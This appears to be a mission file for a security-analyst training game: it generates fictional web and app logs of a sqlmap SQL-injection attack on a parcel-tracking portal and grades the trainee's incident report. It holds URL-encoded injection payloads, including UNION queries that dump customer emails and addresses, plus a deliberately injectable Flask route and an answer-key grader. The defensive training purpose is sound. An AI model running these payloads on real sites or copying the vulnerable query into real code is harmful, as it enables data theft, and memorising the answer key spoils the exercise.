import type { GameSnapshot, GradeCheck, GradeResult, Mission, MissionData, ShellHost } from '../../../core/types'
import { BASE_EMPLOYEES, CONTACTS } from '../../company'

// Mission: an error spike on the customer tracking portal turns out to be SQL injection.
// The web server's logs are not in the SIEM yet, so the analyst reads them over SSH.
// Every name, IP and domain is fictional; public IPs come from documentation ranges (RFC 5737).

const DAY = '2026-03-17'
const ATTACKER = '203.0.113.77'
const CRAWLER = '192.0.2.61'
const CUSTOMER_TYPO = '198.51.100.140'
const HEALTHCHECK = '10.10.2.5'
const ANALYST_IP = '10.20.4.15'
const ALERT_ID = 'ALR-2057'

const t = (hms: string) => `${DAY}T${hms}Z`

function toSec(hms: string) {
  const [h, m, s] = hms.split(':').map(Number)
  return h * 3600 + m * 60 + s
}
function toHms(sec: number) {
  const pad = (n: number) => String(n).padStart(2, '0')
  return `${pad(Math.floor(sec / 3600))}:${pad(Math.floor((sec % 3600) / 60))}:${pad(sec % 60)}`
}

function rng(seed: number) {
  return () => {
    seed = (seed * 1103515245 + 12345) & 0x7fffffff
    return seed / 0x7fffffff
  }
}

interface Hit { sec: number; ip: string; method?: string; path: string; status: number; bytes: number; ref?: string; ua: string }

const UA = {
  chrome: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
  safari: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1',
  firefox: 'Mozilla/5.0 (X11; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0',
  android: 'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36',
  edge: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0',
  attackerBrowser: 'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0',
  sqlmap: 'sqlmap/1.8.3#stable (https://sqlmap.org)',
  bot: 'Mozilla/5.0 (compatible; ExampleBot/2.1; +https://bot.example.com/about)',
  probe: 'HAProxy/2.8 health-check',
}

const PAGE = 1873 // a normal tracking result page
const NOT_FOUND = 1490 // "no shipment with that number"
const ERR = 312 // generic 500 page

/** the injection payloads, in the order sqlmap sends them */
function attackHits(): Hit[] {
  const hits: Hit[] = []
  const q = (payload: string) => `/track?id=ORB-10001${payload}`
  // manual probing with a browser
  const recon: [string, string, number, number][] = [
    ['10:02:11', '/', 200, 2154],
    ['10:02:12', '/static/app.css', 200, 8812],
    ['10:02:30', q(''), 200, PAGE],
    ['10:02:41', q('%27'), 500, ERR],
    ['10:02:58', q('%27--%20-'), 200, PAGE],
    ['10:03:14', '/robots.txt', 200, 67],
    ['10:03:22', '/admin', 404, 162],
    ['10:03:52', q('%27%20ORDER%20BY%201--%20-'), 200, PAGE],
  ]
  for (const [hms, path, status, bytes] of recon) hits.push({ sec: toSec(hms), ip: ATTACKER, path, status, bytes, ua: UA.attackerBrowser })

  // automated run
  const r = rng(77)
  let sec = toSec('10:05:02')
  const send = (payload: string, status: number, bytes: number, slow = false) => {
    hits.push({ sec, ip: ATTACKER, path: q(payload), status, bytes, ua: UA.sqlmap })
    sec += slow ? 6 : r() < 0.5 ? 1 : 2
  }
  for (let i = 0; i < 6; i++) {
    const n = 4127 + i * 311
    send(`%27%20AND%20${n}%3D${n}--%20-`, 200, PAGE)
    send(`%27%20AND%20${n}%3D${n + 1}--%20-`, 200, NOT_FOUND)
  }
  for (let i = 0; i < 10; i++) send(`%27%20AND%20${7001 + i}%3DCAST%28%28CHR%28113%29%7C%7CCHR%28118%29%29%3A%3Atext%20AS%20NUMERIC%29--%20-`, 500, ERR)
  for (let i = 0; i < 8; i++) send(`%27%3BSELECT%20PG_SLEEP%285%29--%20-`, 200, NOT_FOUND, true)
  for (let n = 1; n <= 10; n++) send(`%27%20ORDER%20BY%20${n}--%20-`, n <= 6 ? 200 : 500, n <= 6 ? PAGE : ERR)
  for (let n = 1; n <= 6; n++) send(`%27%20UNION%20ALL%20SELECT%20${Array(n).fill('NULL').join('%2C')}--%20-`, n === 6 ? 200 : 500, n === 6 ? PAGE + 4 : ERR)
  for (const f of ['VERSION%28%29', 'CURRENT_USER', 'CURRENT_DATABASE%28%29']) send(`%27%20UNION%20ALL%20SELECT%20NULL%2C${f}%2CNULL%2CNULL%2CNULL%2CNULL--%20-`, 200, 1942 + Math.floor(r() * 60))
  for (let i = 0; i < 6; i++) send(`%27%20UNION%20ALL%20SELECT%20NULL%2Ctable_name%2CNULL%2CNULL%2CNULL%2CNULL%20FROM%20information_schema.tables%20OFFSET%20${i * 50}%20LIMIT%2050--%20-`, 200, 2600 + Math.floor(r() * 1200))
  for (let i = 0; i < 4; i++) send(`%27%20UNION%20ALL%20SELECT%20NULL%2Ccolumn_name%2Cdata_type%2CNULL%2CNULL%2CNULL%20FROM%20information_schema.columns%20WHERE%20table_name%3D%27customers%27%20OFFSET%20${i * 10}--%20-`, 200, 2210 + Math.floor(r() * 300))
  for (let i = 0; i < 24; i++) send(`%27%20UNION%20ALL%20SELECT%20NULL%2Cemail%2Cfull_name%2Cphone%2Caddress%2CNULL%20FROM%20public.customers%20OFFSET%20${i * 500}%20LIMIT%20500--%20-`, 200, 48000 + Math.floor(r() * 13000))
  return hits
}

const CUSTOMER_IPS = [
  '198.51.100.12', '198.51.100.19', '198.51.100.27', '198.51.100.33', '198.51.100.41', '198.51.100.48', '198.51.100.56',
  '198.51.100.63', '198.51.100.88', '198.51.100.91', '198.51.100.104', '198.51.100.117', '198.51.100.129', '198.51.100.152',
  '198.51.100.166', '198.51.100.178', '198.51.100.190', '198.51.100.203', '198.51.100.219', '198.51.100.231',
  '192.0.2.14', '192.0.2.23', '192.0.2.38', '192.0.2.45', '192.0.2.57', '192.0.2.72', '192.0.2.86', '192.0.2.99',
  '192.0.2.118', '192.0.2.131', '192.0.2.147', '192.0.2.163', '192.0.2.178', '192.0.2.194', '192.0.2.211', '192.0.2.236',
]

function trafficHits(from: number, to: number, seed: number, today: boolean): Hit[] {
  const r = rng(seed)
  const hits: Hit[] = []
  // load balancer health check, once a minute
  for (let s = from; s <= to; s += 60) hits.push({ sec: s, ip: HEALTHCHECK, path: '/healthz', status: 200, bytes: 2, ua: UA.probe })
  // customers looking up their parcels
  const uas = [UA.chrome, UA.safari, UA.firefox, UA.android, UA.edge]
  const visits = Math.round((to - from) / 220)
  for (let i = 0; i < visits; i++) {
    const ip = CUSTOMER_IPS[Math.floor(r() * CUSTOMER_IPS.length)]
    const ua = uas[Math.floor(r() * uas.length)]
    let s = from + Math.floor(r() * (to - from - 120))
    if (today && s > toSec('10:01:00') && s < toSec('10:09:00')) s -= 1800 // keep the attack window readable
    const ref = 'https://track.orbitae.example/'
    hits.push({ sec: s, ip, path: '/', status: 200, bytes: 2154, ua })
    hits.push({ sec: s + 1, ip, path: '/static/app.css', status: 200, bytes: 8812, ref, ua })
    hits.push({ sec: s + 1, ip, path: '/static/app.js', status: 200, bytes: 23410, ref, ua })
    const id = 10000 + Math.floor(r() * 39000)
    const found = r() > 0.12
    hits.push({ sec: s + 8 + Math.floor(r() * 30), ip, path: `/track?id=ORB-${id}`, status: found ? 200 : 404, bytes: found ? PAGE : NOT_FOUND, ref, ua })
  }
  // a search-engine crawler working through the site all morning
  const pages = ['/', '/about', '/contact', '/faq', '/sitemap.xml', '/static/logo.svg', '/legal/privacy', '/legal/terms', '/careers', '/news/2025-new-hub-lyon', '/old-tracking.php']
  const crawl = Math.round((to - from) / 118)
  for (let i = 0; i < crawl; i++) {
    const p = pages[i % pages.length]
    hits.push({ sec: from + 300 + Math.floor(((to - from - 600) * i) / crawl) + Math.floor(r() * 40), ip: CRAWLER, path: p, status: p.endsWith('.php') ? 404 : 200, bytes: p.endsWith('.php') ? 162 : 1200 + Math.floor(r() * 3000), ua: UA.bot })
  }
  if (today) {
    // a customer pastes their tracking number with a stray quote: one error, then the right page
    const s = toSec('08:41:07')
    hits.push({ sec: s, ip: CUSTOMER_TYPO, path: '/track?id=ORB-20481%27', status: 500, bytes: ERR, ref: 'https://track.orbitae.example/', ua: UA.safari })
    hits.push({ sec: s + 9, ip: CUSTOMER_TYPO, path: '/track?id=ORB-20481', status: 200, bytes: PAGE, ref: 'https://track.orbitae.example/', ua: UA.safari })
  }
  return hits
}

function nginxLine(day: string, h: Hit) {
  const [y, mo, d] = day.split('-')
  const mon = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][Number(mo) - 1]
  return `${h.ip} - - [${d}/${mon}/${y}:${toHms(h.sec)} +0000] "${h.method ?? 'GET'} ${h.path} HTTP/1.1" ${h.status} ${h.bytes} "${h.ref ?? '-'}" "${h.ua}"`
}

const byTime = (a: Hit, b: Hit) => a.sec - b.sec

export function buildAccessLog() {
  const hits = [...trafficHits(toSec('06:00:00'), toSec('10:20:00'), 5, true), ...attackHits()].sort(byTime)
  return hits.map((h) => nginxLine(DAY, h)).join('\n') + '\n'
}

function appLog() {
  const entries: [number, string][] = [
    [toSec('06:00:04'), `${DAY} 06:00:04,201 INFO  gunicorn: Booting worker with pid: 1187`],
    [toSec('06:00:04'), `${DAY} 06:00:04,377 INFO  track: connected to db-01.orbitae.example:5432/tracking`],
    [toSec('10:06:30'), `${DAY} 10:06:30,004 WARN  track.health: 5xx ratio 21.4% over the last 5 min (threshold 5%)`],
  ]
  const query = (id: string) => `SELECT id, tracking_id, status, eta, city, updated_at FROM shipments WHERE tracking_id = '${id}'`
  const sqlErr = (sec: number, msg: string, id: string) => {
    entries.push([sec, `${DAY} ${toHms(sec)},${String(100 + (sec % 800)).padStart(3, '0')} ERROR track.routes: lookup failed: ${msg}\n    query: ${query(id)}`])
  }
  sqlErr(toSec('08:41:07'), 'unterminated quoted string at or near "\'ORB-20481\'\'"', "ORB-20481'")
  for (const h of attackHits().filter((x) => x.status === 500)) {
    const id = decodeURIComponent(h.path.split('id=')[1])
    const msg = /UNION/.test(id) ? 'each UNION query must have the same number of columns'
      : /ORDER BY/.test(id) ? `ORDER BY position ${id.match(/BY (\d+)/)?.[1]} is not in select list`
      : /CAST/.test(id) ? 'invalid input syntax for type numeric: "qv"'
      : `unterminated quoted string at or near "'${id}'"`
    sqlErr(h.sec, msg, id)
  }
  return entries.sort((a, b) => a[0] - b[0]).map((e) => e[1]).join('\n') + '\n'
}

const ROUTES_PY = `from flask import Blueprint, render_template, request
from .db import get_cursor

bp = Blueprint("track", __name__)


@bp.route("/track")
def track():
    tracking_id = request.args.get("id", "")
    cur = get_cursor()
    # TODO(r.costa): move to parameterised queries before the next release
    cur.execute(
        f"SELECT id, tracking_id, status, eta, city, updated_at FROM shipments WHERE tracking_id = '{tracking_id}'"
    )
    rows = cur.fetchall()
    if not rows:
        return render_template("not_found.html", tracking_id=tracking_id), 404
    return render_template("shipment.html", rows=rows)
`

const NGINX_CONF = `server {
    listen 443 ssl http2;
    server_name track.orbitae.example;

    ssl_certificate     /etc/ssl/orbitae/track.crt;
    ssl_certificate_key /etc/ssl/orbitae/track.key;

    access_log /var/log/nginx/access.log combined;
    error_log  /var/log/nginx/error.log warn;

    location /static/ { root /srv/track; expires 7d; }
    location /healthz { return 200 "ok"; }

    location / {
        proxy_pass http://127.0.0.1:8000;
        proxy_set_header X-Forwarded-For $remote_addr;
    }
}
`

const README = `web-01 · track.orbitae.example (customer shipment tracking portal)
====================================================================

Analyst account: READ ONLY. You are in the "adm" group so you can read /var/log.

  Web server logs   /var/log/nginx/access.log   (today, rotated at 06:00)
                    /var/log/nginx/access.log.1 (yesterday)
  Application log   /var/log/track/app.log
  Application code  /srv/track/app/

These logs are NOT in the SIEM yet (ticket INFRA-1182), so investigate here.
Do not change anything on this host. Containment is done on the perimeter
firewall; fixes to the application go through the L2 and the dev team.
`

function server(): ShellHost {
  const now = t('10:21:07')
  const log = buildAccessLog()
  return {
    hostname: 'web-01',
    fqdn: 'web-01.orbitae.example',
    ip: '10.10.4.21',
    user: 'analyst',
    groups: ['adm'],
    home: '/home/analyst',
    flavor: 'bash',
    now,
    uname: 'Linux web-01 6.1.0-18-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.76-1 (2024-02-01) x86_64',
    motd: [
      '  ____       _     _ _',
      ' / __ \\ _ __| |__ (_) |_ __ _  ___',
      '| |  | | \'__| \'_ \\| | __/ _` |/ _ \\   web-01 · track.orbitae.example',
      '| |__| | |  | |_) | | || (_| |  __/   Authorised use only. Activity is logged.',
      ' \\____/|_|  |_.__/|_|\\__\\__,_|\\___|   Read ~/README.txt before you start.',
    ].join('\n'),
    lastLogin: `Last login: Mon Mar 16 15:48:02 2026 from ${ANALYST_IP}`,
    files: {
      '/home/analyst/README.txt': README,
      '/home/analyst/.bashrc': "# ~/.bashrc\nalias ll='ls -l'\nexport HISTSIZE=5000\n",
      '/var/log/nginx/access.log': log,
      '/var/log/nginx/access.log.1': trafficHits(toSec('06:00:00'), toSec('09:30:00'), 11, false).sort(byTime).map((h) => nginxLine('2026-03-16', h)).join('\n') + '\n',
      '/var/log/nginx/error.log': `2026/03/17 06:00:01 [notice] 812#812: signal process started\n2026/03/17 06:00:01 [notice] 812#812: reopening logs\n`,
      '/var/log/track/app.log': appLog(),
      '/var/log/auth.log': [
        `Mar 17 06:12:44 web-01 sshd[1311]: Accepted publickey for deploy from 10.10.1.8 port 50122 ssh2: ED25519 SHA256:p2x1Yh0Xb7`,
        `Mar 17 06:14:02 web-01 sshd[1311]: pam_unix(sshd:session): session closed for user deploy`,
        `Mar 17 10:21:05 web-01 sshd[2290]: Accepted publickey for analyst from ${ANALYST_IP} port 51544 ssh2: ED25519 SHA256:Tq8m3VqP0d`,
      ].join('\n') + '\n',
      '/srv/track/app/routes.py': ROUTES_PY,
      '/srv/track/app/db.py': 'import os\nimport psycopg\n\n_conn = psycopg.connect(os.environ["TRACK_DB_DSN"])\n\n\ndef get_cursor():\n    return _conn.cursor()\n',
      '/srv/track/app/__init__.py': 'from flask import Flask\nfrom .routes import bp\n\napp = Flask(__name__)\napp.register_blueprint(bp)\n',
      '/srv/track/.env': 'TRACK_DB_DSN=postgresql://track_app:********@db-01.orbitae.example:5432/tracking\n',
      '/srv/track/static/app.css': '/* minified */\n',
      '/etc/nginx/sites-enabled/track.conf': NGINX_CONF,
      '/etc/hostname': 'web-01\n',
      '/etc/os-release': 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nNAME="Debian GNU/Linux"\nVERSION_ID="12"\nVERSION="12 (bookworm)"\nID=debian\n',
      '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nsshd:x:110:65534::/run/sshd:/usr/sbin/nologin\ndeploy:x:1000:1000:Deploy bot:/home/deploy:/bin/bash\nanalyst:x:1001:1001:SOC analyst (read only):/home/analyst:/bin/bash\n',
      '/etc/shadow': 'root:*:19800:0:99999:7:::\n',
    },
    dirs: ['/root', '/tmp', '/home/deploy', '/var/www'],
    meta: {
      '/var/log/nginx/access.log': { owner: 'www-data', group: 'adm', mode: '-rw-r-----', mtime: t('10:20:00') },
      '/var/log/nginx/access.log.1': { owner: 'www-data', group: 'adm', mode: '-rw-r-----', mtime: t('06:00:01') },
      '/var/log/nginx/error.log': { owner: 'www-data', group: 'adm', mode: '-rw-r-----', mtime: t('06:00:01') },
      '/var/log/track/app.log': { owner: 'www-data', group: 'adm', mode: '-rw-r-----', mtime: t('10:06:30') },
      '/var/log/auth.log': { owner: 'root', group: 'adm', mode: '-rw-r-----', mtime: t('10:21:05') },
      '/srv/track/.env': { owner: 'www-data', group: 'www-data', mode: '-rw-------' },
      '/etc/shadow': { owner: 'root', group: 'shadow', mode: '-rw-r-----' },
      '/root': { owner: 'root', group: 'root', mode: 'drwx------' },
      '/home/deploy': { owner: 'deploy', group: 'deploy', mode: 'drwx------' },
    },
    procs: [
      { user: 'root', pid: 1, ppid: 0, cpu: 0, mem: 0.3, start: '06:00', time: '0:02', cmd: '/sbin/init' },
      { user: 'root', pid: 512, ppid: 1, cpu: 0, mem: 0.2, start: '06:00', time: '0:00', cmd: '/usr/sbin/cron -f' },
      { user: 'root', pid: 538, ppid: 1, cpu: 0, mem: 0.4, start: '06:00', time: '0:01', cmd: '/usr/sbin/rsyslogd -n -iNONE' },
      { user: 'root', pid: 601, ppid: 1, cpu: 0, mem: 0.3, start: '06:00', time: '0:00', cmd: 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups' },
      { user: 'root', pid: 812, ppid: 1, cpu: 0, mem: 0.2, start: '06:00', time: '0:00', cmd: 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;' },
      { user: 'www-data', pid: 813, ppid: 812, cpu: 0.3, mem: 0.5, start: '06:00', time: '0:41', cmd: 'nginx: worker process' },
      { user: 'www-data', pid: 814, ppid: 812, cpu: 0.2, mem: 0.5, start: '06:00', time: '0:37', cmd: 'nginx: worker process' },
      { user: 'www-data', pid: 1180, ppid: 1, cpu: 0.1, mem: 1.9, start: '06:00', time: '0:05', cmd: '/srv/track/venv/bin/python3 /srv/track/venv/bin/gunicorn -w 2 -b 127.0.0.1:8000 app:app' },
      { user: 'www-data', pid: 1187, ppid: 1180, cpu: 1.2, mem: 3.4, start: '06:00', time: '1:12', cmd: '/srv/track/venv/bin/python3 /srv/track/venv/bin/gunicorn -w 2 -b 127.0.0.1:8000 app:app' },
      { user: 'www-data', pid: 1188, ppid: 1180, cpu: 0.9, mem: 3.2, start: '06:00', time: '0:58', cmd: '/srv/track/venv/bin/python3 /srv/track/venv/bin/gunicorn -w 2 -b 127.0.0.1:8000 app:app' },
      { user: 'root', pid: 2290, ppid: 601, cpu: 0, mem: 0.2, start: '10:21', time: '0:00', cmd: 'sshd: analyst [priv]' },
      { user: 'analyst', pid: 2297, ppid: 2290, cpu: 0, mem: 0.1, start: '10:21', time: '0:00', cmd: 'sshd: analyst@pts/0' },
      { user: 'analyst', pid: 2298, ppid: 2297, cpu: 0, mem: 0.1, start: '10:21', time: '0:00', tty: 'pts/0', cmd: '-bash' },
    ],
    sockets: [
      { proto: 'tcp', state: 'LISTEN', local: '0.0.0.0:22', peer: '0.0.0.0:*', pid: 601, prog: 'sshd' },
      { proto: 'tcp', state: 'LISTEN', local: '0.0.0.0:443', peer: '0.0.0.0:*', pid: 812, prog: 'nginx' },
      { proto: 'tcp', state: 'LISTEN', local: '0.0.0.0:80', peer: '0.0.0.0:*', pid: 812, prog: 'nginx' },
      { proto: 'tcp', state: 'LISTEN', local: '127.0.0.1:8000', peer: '0.0.0.0:*', pid: 1180, prog: 'gunicorn' },
      { proto: 'tcp', state: 'ESTAB', local: '10.10.4.21:22', peer: `${ANALYST_IP}:51544`, pid: 2290, prog: 'sshd' },
      { proto: 'tcp', state: 'ESTAB', local: '10.10.4.21:41870', peer: '10.10.6.12:5432', pid: 1187, prog: 'gunicorn' },
      { proto: 'tcp', state: 'ESTAB', local: '10.10.4.21:41874', peer: '10.10.6.12:5432', pid: 1188, prog: 'gunicorn' },
      { proto: 'udp', state: 'UNCONN', local: '0.0.0.0:68', peer: '0.0.0.0:*' },
    ],
    logins: [
      { user: 'analyst', tty: 'pts/0', from: ANALYST_IP, start: t('10:21:05') },
      { user: 'deploy', tty: 'pts/0', from: '10.10.1.8', start: t('06:12:44'), end: t('06:14:02') },
      { user: 'analyst', tty: 'pts/0', from: ANALYST_IP, start: '2026-03-16T15:48:02Z', end: '2026-03-16T16:05:40Z' },
      { user: 'deploy', tty: 'pts/1', from: '10.10.1.8', start: '2026-03-16T06:11:58Z', end: '2026-03-16T06:13:20Z' },
    ],
  }
}

function data(): MissionData {
  return {
    alerts: [
      { id: ALERT_ID, titleKey: 'alerts.a2057.title', descKey: 'alerts.a2057.desc', severity: 'high', time: t('10:06:30'), source: 'APM (track-web)', status: 'new', isMissionAlert: true },
      { id: 'ALR-2058', titleKey: 'alerts.a2058.title', descKey: 'alerts.a2058.desc', severity: 'low', time: t('10:12:00'), source: 'Certificate monitor', status: 'new' },
      { id: 'ALR-2054', titleKey: 'alerts.a2054.title', descKey: 'alerts.a2054.desc', severity: 'medium', time: t('09:31:44'), source: 'EDR', status: 'in_progress', assignee: 'd.amorim' },
      { id: 'ALR-2050', titleKey: 'alerts.a2050.title', descKey: 'alerts.a2050.desc', severity: 'low', time: t('07:02:10'), source: 'Mail gateway', status: 'closed', assignee: 'd.amorim', verdict: 'false_positive' },
    ],
    logs: [],
    intel: [
      { indicator: ATTACKER, type: 'ip', score: 91, summaryKey: 'intel.attacker', tags: ['sql-injection', 'web-scanner', 'sqlmap'], reports: 212, asn: 'AS64501 (ExampleCloud VPS)', country: 'RO', firstSeen: '2026-01-19' },
      { indicator: CRAWLER, type: 'ip', score: 2, summaryKey: 'intel.crawler', tags: ['crawler', 'verified-bot'], reports: 0, asn: 'AS64496 (Example Search)', country: 'US' },
      { indicator: CUSTOMER_TYPO, type: 'ip', score: 0, summaryKey: 'intel.home', tags: ['residential'], reports: 0, asn: 'AS64511 (Example Broadband)', country: 'FR' },
    ],
    employees: BASE_EMPLOYEES.map((e) => ({ ...e })),
    contacts: CONTACTS,
    wiki: [
      { id: 'soc02-briefing', ns: 'soc02', titleKey: 'wiki.briefing.title', bodyKey: 'wiki.briefing.body' },
      { id: 'rb-web-01', ns: 'soc02', titleKey: 'wiki.runbook.title', bodyKey: 'wiki.runbook.body' },
      { id: 'terminal-guide', ns: 'wiki', titleKey: 'terminal.title', bodyKey: 'terminal.body' },
      { id: 'triage', ns: 'wiki', titleKey: 'triage.title', bodyKey: 'triage.body' },
      { id: 'escalation', ns: 'wiki', titleKey: 'escalation.title', bodyKey: 'escalation.body' },
      { id: 'reporting', ns: 'wiki', titleKey: 'reporting.title', bodyKey: 'reporting.body' },
    ],
    blockedIps: ['192.0.2.200'],
    servers: [server()],
  }
}

const norm = (s: string | undefined) => (s ?? '').toLowerCase().trim()

function grade(s: GameSnapshot): GradeResult {
  const ev = s.events
  const rep = s.report
  const alert = s.data.alerts.find((a) => a.id === ALERT_ID)
  const onServer = ev.filter((e): e is Extract<typeof e, { type: 'term.cmd' }> => e.type === 'term.cmd' && e.host === 'web-01')
  const wrongBlocks = s.data.blockedIps.filter((ip) => ip !== ATTACKER && ip !== '192.0.2.200')
  const has = (v: string | undefined, ...needles: string[]) => needles.every((n) => norm(v).includes(n))

  const checks: GradeCheck[] = [
    { id: 'assigned', points: 1, key: 'grade.assigned', ok: ev.some((e) => e.type === 'alert.assign' && e.alertId === ALERT_ID && e.to === s.me) },
    { id: 'ssh', points: 1, key: 'grade.ssh', ok: onServer.length > 0 },
    { id: 'readLog', points: 1, key: 'grade.readLog', ok: onServer.some((e) => /access\.log/.test(e.cmd)) },
    { id: 'count', points: 1, key: 'grade.count', ok: onServer.some((e) => /uniq\s+-\w*c|wc\s+-\w*l|grep\s+(-\w+\s+)*-\w*c/.test(e.cmd)) },
    { id: 'intel', points: 1, key: 'grade.intel', ok: ev.some((e) => e.type === 'intel.lookup' && e.indicator === ATTACKER) },
    { id: 'block', points: 2, key: 'grade.block', ok: s.data.blockedIps.includes(ATTACKER) },
    { id: 'noWrongBlock', points: 1, key: 'grade.noWrongBlock', ok: wrongBlocks.length === 0 },
    { id: 'verdict', points: 2, key: 'grade.verdict', ok: rep.verdict === 'true_positive' || alert?.verdict === 'true_positive' },
    { id: 'escalate', points: 2, key: 'grade.escalate', ok: rep.escalate_to === 'l.sagas' },
    { id: 'where', points: 1, key: 'grade.where', ok: has(rep.attacker_ip, ATTACKER) },
    { id: 'requests', points: 2, key: 'grade.requests', ok: (norm(rep.requests).match(/\d+/)?.[0] ?? '') === String(SOC02_FACTS.REQUESTS) },
    { id: 'tool', points: 1, key: 'grade.tool', ok: has(rep.tool, 'sqlmap') },
    { id: 'target', points: 1, key: 'grade.target', ok: has(rep.target, 'track') && /\bid\b/.test(norm(rep.target)) },
    { id: 'when', points: 1, key: 'grade.when', ok: has(rep.start_time, SOC02_FACTS.FIRST.slice(0, 5)) && has(rep.end_time, SOC02_FACTS.LAST.slice(0, 5)) },
    { id: 'exposed', points: 2, key: 'grade.exposed', ok: rep.exposed === 'yes' },
    { id: 'table', points: 1, key: 'grade.table', ok: has(rep.table, 'customers') },
    { id: 'why', points: 1, key: 'grade.why', ok: norm(rep.summary).length >= 80 },
  ]
  const max = checks.reduce((n, c) => n + c.points, 0)
  const score = checks.reduce((n, c) => n + (c.ok ? c.points : 0), 0)
  return { checks, score, max }
}

const attack = attackHits()

/** facts the grader and the tests rely on, derived from the generated logs */
export const SOC02_FACTS = {
  ATTACKER,
  CRAWLER,
  ALERT_ID,
  REQUESTS: attack.length,
  FIRST: toHms(attack[0].sec),
  LAST: toHms(attack[attack.length - 1].sec),
}

export const soc02: Mission = {
  id: 'soc-02',
  track: 'soc',
  order: 2,
  difficulty: 2,
  ns: 'soc02',
  apps: ['soc', 'terminal', 'intel', 'firewall', 'wiki'],
  startPage: 'soc02-briefing',
  data,
  report: [
    { id: 'verdict', kind: 'select', labelKey: 'report.verdict', options: [
      { value: '', labelKey: 'report.choose' },
      { value: 'true_positive', labelKey: 'report.tp' },
      { value: 'false_positive', labelKey: 'report.fp' },
    ] },
    { id: 'attacker_ip', kind: 'text', labelKey: 'report.where', hintKey: 'report.whereHint' },
    { id: 'requests', kind: 'text', labelKey: 'report.requests', hintKey: 'report.requestsHint' },
    { id: 'tool', kind: 'text', labelKey: 'report.tool', hintKey: 'report.toolHint' },
    { id: 'target', kind: 'text', labelKey: 'report.target', hintKey: 'report.targetHint' },
    { id: 'start_time', kind: 'text', labelKey: 'report.start', hintKey: 'report.timeHint' },
    { id: 'end_time', kind: 'text', labelKey: 'report.end', hintKey: 'report.timeHint' },
    { id: 'exposed', kind: 'select', labelKey: 'report.exposed', options: [
      { value: '', labelKey: 'report.choose' },
      { value: 'yes', labelKey: 'report.exposedYes' },
      { value: 'no', labelKey: 'report.exposedNo' },
    ] },
    { id: 'table', kind: 'text', labelKey: 'report.table', hintKey: 'report.tableHint' },
    { id: 'summary', kind: 'textarea', labelKey: 'report.summary', hintKey: 'report.summaryHint' },
    { id: 'escalate_to', kind: 'select', labelKey: 'report.escalate', options: [
      { value: '', labelKey: 'report.noEscalation' },
      { value: 'l.sagas', labelKey: 'report.toL2' },
      { value: 't.kamers', labelKey: 'report.toEngineer' },
      { value: 'p.nair', labelKey: 'report.toManager' },
    ] },
  ],
  grade,
}
